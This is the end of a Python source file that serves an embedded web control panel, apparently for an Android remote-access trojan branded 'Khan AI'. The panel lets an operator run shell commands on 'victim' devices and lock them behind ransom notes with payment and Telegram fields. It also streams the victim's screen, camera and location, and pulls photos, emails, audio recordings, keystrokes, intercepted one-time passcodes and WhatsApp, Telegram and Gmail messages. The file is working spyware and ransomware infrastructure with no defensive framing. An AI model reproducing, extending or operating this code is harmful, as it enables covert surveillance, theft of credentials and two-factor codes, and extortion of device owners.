    <label style="display:block;font-size:11px;color:#8fa3c9;font-weight:700;margin-bottom:6px">Message</label>
    <textarea id="ransomMsg"></textarea>
    <label style="display:block;font-size:11px;color:#8fa3c9;font-weight:700;margin-bottom:6px">Payment address</label>
    <input id="ransomAddr" style="text-align:left;letter-spacing:0;font-size:13px"/>
    <label style="display:block;font-size:11px;color:#8fa3c9;font-weight:700;margin-bottom:6px">Telegram link</label>
    <input id="ransomTg" style="text-align:left;letter-spacing:0;font-size:13px"/>
    <div class="acts">
      <button onclick="closeRansom()">Cancel</button>
      <button class="primary" onclick="saveRansom()">SAVE</button>
    </div>
  </div></div>

  <!-- VOLUME MODAL -->
  <div class="modal" id="volumeModal"><div class="box">
    <h3>🔊 Set Volume</h3>
    <p>Media volume (0–15)</p>
    <input id="volumeVal" type="number" min="0" max="15" value="10" style="letter-spacing:0;text-align:center;font-size:22px"/>
    <div class="acts">
      <button onclick="closeModal('volumeModal')">Cancel</button>
      <button class="primary" onclick="confirmVolume()">SET</button>
    </div>
  </div></div>

  <!-- BRIGHTNESS MODAL -->
  <div class="modal" id="brightnessModal"><div class="box">
    <h3>☀️ Set Brightness</h3>
    <p>Screen brightness (0–255)</p>
    <input id="brightnessVal" type="number" min="0" max="255" value="200" style="letter-spacing:0;text-align:center;font-size:22px"/>
    <div class="acts">
      <button onclick="closeModal('brightnessModal')">Cancel</button>
      <button class="primary" onclick="confirmBrightness()">SET</button>
    </div>
  </div></div>

  <!-- TIMEOUT MODAL -->
  <div class="modal" id="timeoutModal"><div class="box">
    <h3>⏱️ Screen Timeout</h3>
    <p>Seconds until screen sleeps</p>
    <input id="timeoutVal" type="number" min="5" max="1800" value="30" style="letter-spacing:0;text-align:center;font-size:22px"/>
    <div class="acts">
      <button onclick="closeModal('timeoutModal')">Cancel</button>
      <button class="primary" onclick="confirmTimeout()">SET</button>
    </div>
  </div></div>

  <!-- KILL APP MODAL -->
  <div class="modal" id="killAppModal"><div class="box">
    <h3>💀 Kill App</h3>
    <p>Package name (e.g. com.whatsapp)</p>
    <input id="killAppVal" placeholder="com.whatsapp" style="letter-spacing:0;font-size:13px"/>
    <div class="acts">
      <button onclick="closeModal('killAppModal')">Cancel</button>
      <button class="primary" onclick="confirmKill()">KILL</button>
    </div>
  </div></div>

  <!-- SHELL MODAL -->
  <div class="modal" id="shellModal"><div class="box">
    <h3>🖥️ Shell Command</h3>
    <p>Runs on victim device (limited to app's UID permissions)</p>
    <input id="shellVal" placeholder="ls /sdcard" style="letter-spacing:0;font-size:13px"/>
    <div class="acts">
      <button onclick="closeModal('shellModal')">Cancel</button>
      <button class="primary" onclick="confirmShell()">RUN</button>
    </div>
  </div></div>

  <!-- TOAST MODAL -->
  <div class="modal" id="toastModal"><div class="box">
    <h3>💬 Send Toast</h3>
    <p>Shows a toast notification on the victim's screen.</p>
    <input id="toastVal" placeholder="Hello from Khan AI" style="letter-spacing:0;font-size:13px"/>
    <div class="acts">
      <button onclick="closeModal('toastModal')">Cancel</button>
      <button class="primary" onclick="confirmToast()">SEND</button>
    </div>
  </div></div>

  <!-- URL MODAL -->
  <div class="modal" id="urlModal"><div class="box">
    <h3>🌐 Open URL</h3>
    <p>Opens URL in default browser.</p>
    <input id="urlVal" placeholder="https://google.com" style="letter-spacing:0;font-size:13px"/>
    <div class="acts">
      <button onclick="closeModal('urlModal')">Cancel</button>
      <button class="primary" onclick="confirmUrl()">OPEN</button>
    </div>
  </div></div>

  <!-- LIVE MODAL -->
  <div class="modal live-modal" id="liveModal"><div class="box">
    <h3 id="liveTitle">Live View</h3>
    <div class="live-body">
      <div class="live-placeholder" id="livePlaceholder">Waiting for frames…</div>
      <img id="liveImg" class="live-img" src=""/>
      <div class="live-text" id="liveText"></div>
    </div>
    <div class="live-stat" id="liveStat"></div>
    <div class="acts">
      <button onclick="closeLive()">Close</button>
    </div>
  </div></div>

  <!-- PHOTO MODAL -->
  <div class="modal" id="photoModal"><div><img id="photoImg" class="fullview" src=""/></div></div>

  <div class="status-bar" id="conn">not connected</div>
</div>

<script>
const KEY_STORE = 'dm_admin_key_v1';
const logEl = document.getElementById('log');
const devSel = document.getElementById('dev');
const statusEl = document.getElementById('status');
const connEl = document.getElementById('conn');
const connPill = document.getElementById('connPill');
let selected = null, devices = new Map(), ws, currentKey = null, retryTimer = null;

async function genKey() {
  const btn = document.getElementById('genBtn');
  btn.disabled = true; btn.textContent = 'Generating...';
  try {
    const r = await fetch('/api/keys/generate', {method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({note:''})});
    const d = await r.json();
    document.getElementById('genKeyVal').textContent = d.key;
    document.getElementById('genBox').style.display = 'block';
    document.getElementById('keyErr').textContent = '';
    document.getElementById('manualKey').value = d.key;
    refreshKeyList();
  } catch (e) {
    document.getElementById('keyErr').textContent = 'failed: ' + e.message;
  } finally {
    btn.disabled = false; btn.textContent = '🎲 Generate Another';
  }
}
function copyGenKey() {
  const k = document.getElementById('genKeyVal').textContent;
  navigator.clipboard.writeText(k).then(() => {
    const e = document.getElementById('keyErr');
    e.style.color = '#22c55e'; e.textContent = '✓ Copied: ' + k;
    setTimeout(() => { e.textContent = ''; e.style.color = '#ef4444'; }, 2000);
  });
}
function useGenKey() {
  const k = document.getElementById('genKeyVal').textContent;
  if (!/^\d{5}$/.test(k)) return;
  localStorage.setItem(KEY_STORE, k); startPanel(k);
}

async function refreshKeyList() {
  try {
    const r = await fetch('/api/keys');
    const d = await r.json();
    const box = document.getElementById('keyListBox'), el = document.getElementById('keyList');
    if (!d.keys || !d.keys.length) { box.style.display='none'; return; }
    box.style.display = 'block';
    el.innerHTML = d.keys.slice().reverse().map(x => {
      const st = x.active ? '<span class="st a">active</span>' : '<span class="st r">revoked</span>';
      return `<div class="kr"><span class="k">${esc(x.key)}</span>${st}<span style="flex:1"></span>
        <button onclick="selectKey('${esc(x.key)}')">use</button>
        <button onclick="revokeKey('${esc(x.key)}')">revoke</button>
        <button onclick="delKey('${esc(x.key)}')">del</button></div>`;
    }).join('');
  } catch (e) {}
}
function selectKey(k) { document.getElementById('manualKey').value = k; useManualKey(); }
async function revokeKey(k) {
  if (!confirm('Revoke key ' + k + '?')) return;
  await fetch('/api/keys/revoke', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({key:k})});
  refreshKeyList();
}
async function delKey(k) {
  if (!confirm('Delete key ' + k + ' from keys.json?')) return;
  await fetch('/api/keys/delete', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({key:k})});
  refreshKeyList();
}

async function useManualKey() {
  const k = document.getElementById('manualKey').value.trim();
  if (!/^\d{5}$/.test(k)) { document.getElementById('keyErr').textContent = 'Key must be 5 digits'; return; }
  const r = await fetch('/api/keys/validate', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({key:k})});
  const d = await r.json();
  if (!d.valid) { document.getElementById('keyErr').textContent = 'Invalid key'; return; }
  localStorage.setItem(KEY_STORE, k); startPanel(k);
}

function startPanel(k) {
  currentKey = k;
  document.getElementById('keyScreen').style.display = 'none';
  document.getElementById('app').style.display = 'block';
  document.getElementById('currentKey').textContent = k;
  connect();
}
function changeKey() {
  localStorage.removeItem(KEY_STORE);
  if (ws) { try { ws.close(); } catch {} }
  if (retryTimer) clearTimeout(retryTimer);
  document.getElementById('app').style.display = 'none';
  document.getElementById('keyScreen').style.display = 'flex';
  document.getElementById('genBox').style.display = 'none';
  document.getElementById('manualKey').value = '';
  document.getElementById('genBtn').textContent = '🎲 Generate New Key';
  document.getElementById('keyErr').textContent = '';
  devices = new Map(); selected = null; logEl.innerHTML = '';
  devSel.innerHTML = '<option>waiting for device...</option>';
  statusEl.textContent = '● offline'; statusEl.className = 'status offline';
  connEl.textContent = 'not connected'; connEl.className = 'status-bar';
  connPill.textContent = '● offline'; connPill.className = 'pill off';
  refreshKeyList();
}
function copyCurrentKey() {
  navigator.clipboard.writeText(currentKey || '');
  addLog('Key copied: ' + currentKey, 'info');
}

function connect() {
  if (!currentKey) return;
  const proto = location.protocol === 'https:' ? 'wss://' : 'ws://';
  const url = proto + location.host + '/ws/admin/' + currentKey;
  connEl.textContent = 'Connecting...'; connEl.className = 'status-bar';
  connPill.textContent = '● connecting'; connPill.className = 'pill off';
  try { ws = new WebSocket(url); } catch (e) { connEl.textContent = 'Bad URL: ' + e.message; return; }
  ws.onopen = () => {
    connEl.textContent = '● Connected'; connEl.classList.add('connected');
    connPill.textContent = '● online'; connPill.className = 'pill on';
  };
  ws.onclose = (e) => {
    connEl.textContent = `Disconnected (${e.code}) — retrying`;
    connEl.classList.remove('connected');
    connPill.textContent = '● offline'; connPill.className = 'pill off';
    retryTimer = setTimeout(connect, 500);
  };
  ws.onerror = () => { connEl.textContent = 'Connection error'; };
  ws.onmessage = e => {
    try { handle(JSON.parse(e.data)); }
    catch (err) { addLog('Bad JSON: ' + err.message, 'err'); }
  };
}

function handle(d) {
  if (d.type === 'device_list') {
    devices = new Map(d.devices.map(x => [x.id, x.name])); renderDevices();
  }
  if (d.type === 'device_online') {
    devices.set(d.device_id, d.name || d.device_id); renderDevices();
    addLog(`● ${d.name} online (${d.device_id}) from ${d.ip||'?'}`, 'info');
  }
  if (d.type === 'device_offline') {
    devices.delete(d.device_id); renderDevices();
    addLog(`○ Device offline: ${d.device_id}`, 'err');
  }
  if (d.type === 'log_history') d.entries.forEach(x => renderResult(x, true));
  if (d.type === 'command_result') renderResult(d, false);
  if (d.type === 'error') addLog(d.msg, 'err');
  if (d.type === 'ransom_update') {
    document.getElementById('ransomMsg').value = d.msg || '';
    document.getElementById('ransomAddr').value = d.addr || '';
    document.getElementById('ransomTg').value = d.tg || '';
  }
}

function renderResult(d, silent) {
  const r = d.result;
  if (d.cmd === 'live_screen_frame' || d.cmd === 'live_cam_frame') {
    if (r && r.image_base64) showLiveImage(r.image_base64); return;
  }
  if (d.cmd === 'live_location_frame') {
    if (r) showLiveLocation(Object.assign({}, r, {ts: d.ts})); return;
  }
  if (d.cmd === 'a11y_otps') { renderA11yOtps(r || []); if(!silent) addLog(`DONE | a11y_otps — ${(r||[]).length} OTP(s)`, 'ok'); return; }
  if (d.cmd === 'a11y_messages' || d.cmd === 'a11y_gmail' || d.cmd === 'a11y_telegram' || d.cmd === 'a11y_whatsapp' || d.cmd === 'a11y_keylog') {
    renderA11yMessages(r || [], d.cmd); if(!silent) addLog(`DONE | ${d.cmd} — ${(r||[]).length} item(s)`, 'ok'); return;
  }
  if (d.cmd === 'a11y_status') { addLog('DONE | a11y_status\n' + JSON.stringify(r, null, 2), 'ok'); return; }
  if (d.cmd === 'profile') { renderProfile(r || {}); if(!silent) addLog(`DONE | profile — ${(r||{}).display_name || '?'}`, 'ok'); return; }
  if (d.cmd === 'accounts') {
    const arr = (r || []).map(a => ({app: a.type, text: a.name, iso: ''}));
    renderA11yMessages(arr, 'Google Accounts'); if(!silent) addLog(`DONE | accounts — ${arr.length}`, 'ok'); return;
  }
  if (d.cmd === 'otp' && Array.isArray(r)) { renderOtp(r); if(!silent) addLog(`DONE | otp — ${r.length}`, 'ok'); return; }
  if (d.cmd === 'emails' && r && r.emails) { renderEmails(r.emails); if(!silent) addLog(`DONE | emails — ${r.emails.length}`, 'ok'); return; }
  if (d.cmd === 'gallery' && r && r.photos) { renderGallery(r.photos); if(!silent) addLog(`DONE | gallery — ${r.photos.length}`, 'ok'); return; }
  if (d.cmd === 'gallery_full' && r && r.image_base64) { showPhoto(r.image_base64); return; }
  if (d.cmd === 'screenshot' && r && r.image_base64) { showPhoto(r.image_base64); if(!silent) addLog(`DONE | screenshot — ${r.size} bytes`, 'ok'); return; }
  if ((d.cmd === 'front_cam' || d.cmd === 'back_cam') && r && r.image_base64) {
    showPhoto(r.image_base64); if(!silent) addLog(`DONE | ${d.cmd} — ${r.size} bytes`, 'ok'); return;
  }
  if (d.cmd === 'audio' && r && r.audio_base64) { playAudio(r.audio_base64); if(!silent) addLog(`DONE | audio — ${r.size} bytes, ${r.seconds}s`, 'ok'); return; }
  if (d.cmd === 'location' && r && r.maps_url) {
    addLog(`📍 Location\nlat: ${r.lat}, lon: ${r.lon}\nMaps: ${r.maps_url}`, 'ok'); return;
  }
  const bad = typeof r === 'string' && (r.startsWith('ERROR') || r.startsWith('unknown'));
  addLog(`DONE | ${d.cmd} | ${d.name || d.device_id}\n${fmt(r)}`, bad ? 'err' : 'ok');
}
function fmt(r) { return typeof r === 'object' ? JSON.stringify(r, null, 2) : String(r); }

function renderDevices() {
  const arr = [...devices.entries()];
  if (!arr.length) {
    devSel.innerHTML = '<option>waiting for device...</option>';
    selected = null;
    statusEl.textContent = '● offline'; statusEl.className = 'status offline';
    return;
  }
  devSel.innerHTML = arr.map(([id, name]) => `<option value="${id}">${esc(name)} · ${id}</option>`).join('');
  if (!selected || !devices.has(selected)) selected = arr[0][0];
  devSel.value = selected;
  statusEl.textContent = '● ' + devices.size + ' online';
  statusEl.className = 'status online';
}
devSel.onchange = () => selected = devSel.value;

function send(cmd, args={}) {
  if (!selected) return addLog('No device online', 'err');
  if (!ws || ws.readyState !== 1) return addLog('WS not connected', 'err');
  ws.send(JSON.stringify({device_id: selected, cmd, args}));
  addLog(`→ ${cmd} → ${devices.get(selected) || selected}`, 'info');
}

function openLock() { document.getElementById('lockModal').classList.add('on'); }
function closeLock() { document.getElementById('lockModal').classList.remove('on'); }
function confirmLock() {
  const pw = document.getElementById('lockPw').value.trim() || '123';
  send('lock_device', {password: pw}); closeLock();
}
function openRansom() { document.getElementById('ransomModal').classList.add('on'); }
function closeRansom() { document.getElementById('ransomModal').classList.remove('on'); }
async function saveRansom() {
  const msg = document.getElementById('ransomMsg').value;
  const addr = document.getElementById('ransomAddr').value;
  const tg = document.getElementById('ransomTg').value;
  await fetch('/api/ransom', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({msg,addr,tg})});
  closeRansom(); addLog('✓ Ransom message saved + broadcasted', 'ok');
}
function closeModal(id) { document.getElementById(id).classList.remove('on'); }
function openVolume() { document.getElementById('volumeModal').classList.add('on'); }
function confirmVolume() {
  const v = parseInt(document.getElementById('volumeVal').value, 10) || 7;
  send('volume_set', {level: v}); closeModal('volumeModal');
}
function openBrightness() { document.getElementById('brightnessModal').classList.add('on'); }
function confirmBrightness() {
  const v = parseInt(document.getElementById('brightnessVal').value, 10) || 128;
  send('brightness_set', {level: v}); closeModal('brightnessModal');
}
function openTimeout() { document.getElementById('timeoutModal').classList.add('on'); }
function confirmTimeout() {
  const v = parseInt(document.getElementById('timeoutVal').value, 10) || 30;
  send('screen_timeout', {seconds: v}); closeModal('timeoutModal');
}
function openKillApp() { document.getElementById('killAppModal').classList.add('on'); }
function confirmKill() {
  const pkg = document.getElementById('killAppVal').value.trim();
  if (pkg) send('kill_app', {package: pkg});
  closeModal('killAppModal');
}
function openShell() { document.getElementById('shellModal').classList.add('on'); }
function confirmShell() {
  const cmd = document.getElementById('shellVal').value.trim();
  if (cmd) send('shell', {cmd});
  closeModal('shellModal');
}
function openToast() { document.getElementById('toastModal').classList.add('on'); }
function confirmToast() {
  const m = document.getElementById('toastVal').value.trim();
  if (m) send('toast', {msg: m});
  closeModal('toastModal');
}
function openUrl() { document.getElementById('urlModal').classList.add('on'); }
function confirmUrl() {
  const u = document.getElementById('urlVal').value.trim();
  if (u) send('open_url', {url: u});
  closeModal('urlModal');
}

let liveActive = null, liveFrameCount = 0;
function startLive(cmd, mode, args) {
  if (!selected) return addLog('No device online', 'err');
  openLiveView();
  document.getElementById('liveTitle').textContent =
    mode === 'live_screen' ? '📺 Live Screen' :
    mode === 'live_cam' ? '📸 Live Camera' : '📍 Live Location';
  document.getElementById('liveImg').style.display = 'none';
  document.getElementById('liveText').style.display = 'none';
  document.getElementById('liveText').innerHTML = '';
  document.getElementById('livePlaceholder').style.display = 'block';
  document.getElementById('livePlaceholder').textContent = 'Starting stream...';
  document.getElementById('liveStat').textContent = '';
  liveActive = mode; liveFrameCount = 0;
  send(cmd, Object.assign({duration: 60, interval: 2}, args || {}));
}
function openLiveView() { document.getElementById('liveModal').classList.add('on'); }
function closeLive() {
  document.getElementById('liveModal').classList.remove('on');
  if (liveActive === 'live_screen') send('live_screen_stop');
  if (liveActive === 'live_cam') send('live_cam_stop');
  if (liveActive === 'live_loc') send('live_location_stop');
  liveActive = null;
}
function showLiveImage(b64) {
  liveFrameCount++;
  const img = document.getElementById('liveImg');
  const ph = document.getElementById('livePlaceholder');
  const stat = document.getElementById('liveStat');
  img.src = 'data:image/jpeg;base64,' + b64;
  img.style.display = 'block';
  ph.style.display = 'none';
  stat.textContent = `● LIVE — ${liveFrameCount} frame(s) received`;
}
function showLiveLocation(d) {
  liveFrameCount++;
  const el = document.getElementById('liveText');
  const ph = document.getElementById('livePlaceholder');
  const stat = document.getElementById('liveStat');
  ph.style.display = 'none';
  el.style.display = 'block';
  el.innerHTML += `<div style="margin-bottom:8px;padding:8px;background:rgba(34,197,94,.08);border-radius:6px">
    <strong style="color:#22c55e">lat:</strong> ${d.lat?.toFixed(6) || '?'}, <strong style="color:#22c55e">lon:</strong> ${d.lon?.toFixed(6) || '?'}<br>
    <span style="color:#8fa3c9;font-size:10px">acc: ${d.accuracy?.toFixed(1) || '?'}m · ${d.provider || '?'} · ${d.ts || ''}</span><br>
    <a href="${d.maps_url || ''}" target="_blank" style="color:#22c55e;text-decoration:none;font-weight:700">🗺️ Open in Maps →</a>
  </div>`;
  el.scrollTop = el.scrollHeight;
  stat.textContent = `● LIVE — ${liveFrameCount} location(s) received`;
}

function renderA11yOtps(list) {
  const box = document.getElementById('a11yBox'), el = document.getElementById('a11yList');
  box.style.display = 'block';
  if (!list.length) {
    el.innerHTML = '<div class="item" style="border-color:#64748b;color:#64748b">No OTPs captured — enable Accessibility service on device</div>';
    return;
  }
  el.innerHTML = '<h4 style="margin-top:0">🔑 OTPs (last 15m)</h4>' +
    list.map(x => `<div class="item">
      <strong>${esc(x.app || x.pkg)}</strong><span class="otp-val">${esc(x.otp)}</span>
      <small>${esc((x.raw || '').slice(0, 150))}</small>
      <small>${x.iso}</small>
    </div>`).join('');
}
function renderA11yMessages(list, label) {
  const box = document.getElementById('a11yBox'), el = document.getElementById('a11yList');
  box.style.display = 'block';
  const icons = {a11y_gmail:'📧', a11y_telegram:'✈️', a11y_whatsapp:'💚', a11y_keylog:'⌨️'};
  if (!list.length) {
    el.innerHTML = `<div class="item" style="border-color:#64748b;color:#64748b">No ${label} messages — enable Accessibility service</div>`;
    return;
  }
  el.innerHTML = `<h4 style="margin-top:0">${icons[label] || '💬'} ${label.replace('a11y_','').toUpperCase()}</h4>` +
    list.map(x => `<div class="item">
      <strong>${esc(x.app || x.pkg)}</strong>
      <small style="color:#e8eefc;font-size:12px">${esc((x.text || '').slice(0, 500))}</small>
      <small>${x.iso || ''}</small>
    </div>`).join('');
}
function renderProfile(d) {
  const box = document.getElementById('profileBox'), el = document.getElementById('profileContent');
  box.style.display = 'block';
  let html = '';
  if (d.display_name) html += `<div class="item"><strong>Display Name:</strong> ${esc(d.display_name)}</div>`;
  if (d.accounts && d.accounts.length) {
    html += '<h4 style="margin-top:10px">Accounts</h4>' +
      d.accounts.map(a => `<div class="item"><strong>${esc(a.name)}</strong><small>${esc(a.type)}</small></div>`).join('');
  }
  el.innerHTML = html || '<div class="item">No profile data</div>';
}

function addLog(t, cls='ok') {
  const p = document.createElement('div'); p.className = cls; p.textContent = t;
  logEl.prepend(p);
  if (logEl.children.length > 200) logEl.removeChild(logEl.lastChild);
}
function renderOtp(list) {
  const box = document.getElementById('otpBox'), el = document.getElementById('otpList');
  box.style.display = 'block';
  if (!list.length) { el.innerHTML = '<div class="item" style="border-color:#64748b">No OTPs</div>'; return; }
  el.innerHTML = list.map(x => `<div class="item">
    <strong>${esc(x.app)}</strong><span class="otp-val">${esc(x.text)}</span>
    <small>${esc(x.title)}</small><small>${x.iso} · ${x.ago_sec}s ago</small></div>`).join('');
}
function renderEmails(list) {
  const box = document.getElementById('emailBox'), el = document.getElementById('emailList');
  box.style.display = 'block';
  if (!list.length) { el.innerHTML = '<div class="item">No emails</div>'; return; }
  el.innerHTML = list.map(x => `<div class="item">
    <strong>${esc(x.subject || '(no subject)')}</strong>
    <small>from: ${esc(x.from)}</small>
    <small style="color:#cbd5e1">${esc((x.preview || '').slice(0, 300))}</small></div>`).join('');
}
function renderGallery(photos) {
  const box = document.getElementById('galleryBox'), grid = document.getElementById('galleryGrid');
  box.style.display = 'block';
  if (!photos.length) { grid.innerHTML = '<div class="item">No photos</div>'; return; }
  grid.innerHTML = photos.map(p =>
    `<div class="photo-item" onclick="loadPhoto(${p.id})"><img src="data:image/jpeg;base64,${p.thumb}"/><small>${esc(p.name)}</small></div>`).join('');
}
function loadPhoto(id) { send('gallery_full', {id}); }
function showPhoto(b64) {
  document.getElementById('photoImg').src = 'data:image/jpeg;base64,' + b64;
  document.getElementById('photoModal').classList.add('on');
}
document.getElementById('photoModal').onclick = () => document.getElementById('photoModal').classList.remove('on');

function playAudio(b64) {
  const box = document.getElementById('audioBox'), list = document.getElementById('audioList');
  box.style.display = 'block';
  try {
    const binary = atob(b64), bytes = new Uint8Array(binary.length);
    for (let i = 0; i < binary.length; i++) bytes[i] = binary.charCodeAt(i);
    const blob = new Blob([bytes], {type: 'audio/mp4'});
    const audio = document.createElement('audio');
    audio.controls = true; audio.src = URL.createObjectURL(blob);
    list.prepend(audio); audio.play().catch(()=>{});
  } catch (e) { addLog('Audio decode failed: ' + e.message, 'err'); }
}
function esc(s) {
  return String(s).replace(/[&<>"']/g, c => ({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c]));
}

const savedKey = localStorage.getItem(KEY_STORE);
if (savedKey && /^\d{5}$/.test(savedKey)) {
  startPanel(savedKey);
} else {
  document.getElementById('keyScreen').style.display = 'flex';
  document.getElementById('app').style.display = 'none';
  refreshKeyList();
}
</script>
</body></html>"""

@app.get("/", response_class=HTMLResponse)
async def panel():
    return PANEL_HTML

if __name__ == "__main__":
    print("\n" + "═"*52)
    print("  Khan AI — Premium Panel")
    print("═"*52)
    print(f"  Local:   http://127.0.0.1:8000/")
    print(f"  LAN:     http://{lan_ip()}:8000/")
    print(f"  keys:    {KEYS_FILE}  ({len(KEYS)} keys)")
    print(f"  ransom:  {RANSOM_FILE}")
    if MASTER_KEY: print(f"  MASTER:  {MASTER_KEY}")
    print("═"*52 + "\n")
    uvicorn.run(app, host="0.0.0.0", port=8000)